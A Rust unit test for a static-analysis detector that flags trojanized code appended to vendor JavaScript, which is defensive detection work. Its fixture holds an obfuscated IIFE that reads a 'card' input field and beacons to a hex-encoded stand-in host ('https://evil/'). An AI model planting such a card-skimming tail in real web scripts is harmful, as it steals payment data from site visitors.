use std::path::Path;

use crate::analysis::vendor_splice::detect_vendor_splices;
use crate::{Options, Report};

#[test]
fn detects_trojanized_tail_iife_appended_to_benign_vendor_script() {
    let mut benign = String::from("/* vendor utility */\nfunction helper(n) {\n");
    for i in 0..80 {
        benign.push_str(&format!("  var v{i} = n + {i};\n"));
    }
    benign.push_str("  return v0;\n}\n");

    let malicious_tail = r#"
(function (_0x1a2b, _0x3c4d) {
    var _0x5e6f = "\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x76\x69\x6c\x2f";
    var _0x7a8b = document.querySelector("input[name='card']");
    if (_0x7a8b) { navigator.sendBeacon(_0x5e6f, eval(atob("MQ=="))); }
})();
"#;
    let combined = format!("{benign}\n{malicious_tail}");
    let analyzed = prism::analyze_file(Path::new("vendor.js"), &combined, |unit| {
        detect_vendor_splices(unit)
    });
    assert_eq!(analyzed.value.len(), 1, "{:?}", analyzed.value);
    assert_eq!(analyzed.value[0].statement_index, 1);

    let report = Report::run(Path::new("vendor.js"), &combined, &Options::default());
    assert!(
        report.manifest.modules[0]
            .issues
            .iter()
            .any(|i| i.kind == "vendor-splice"),
        "{:?}",
        report.manifest.modules[0].issues
    );

    // Pure benign vendor script should report zero splices.
    let clean = prism::analyze_file(
        Path::new("clean.js"),
        &format!("{benign}\nhelper(1);\n"),
        detect_vendor_splices,
    );
    assert!(clean.value.is_empty(), "{:?}", clean.value);
}
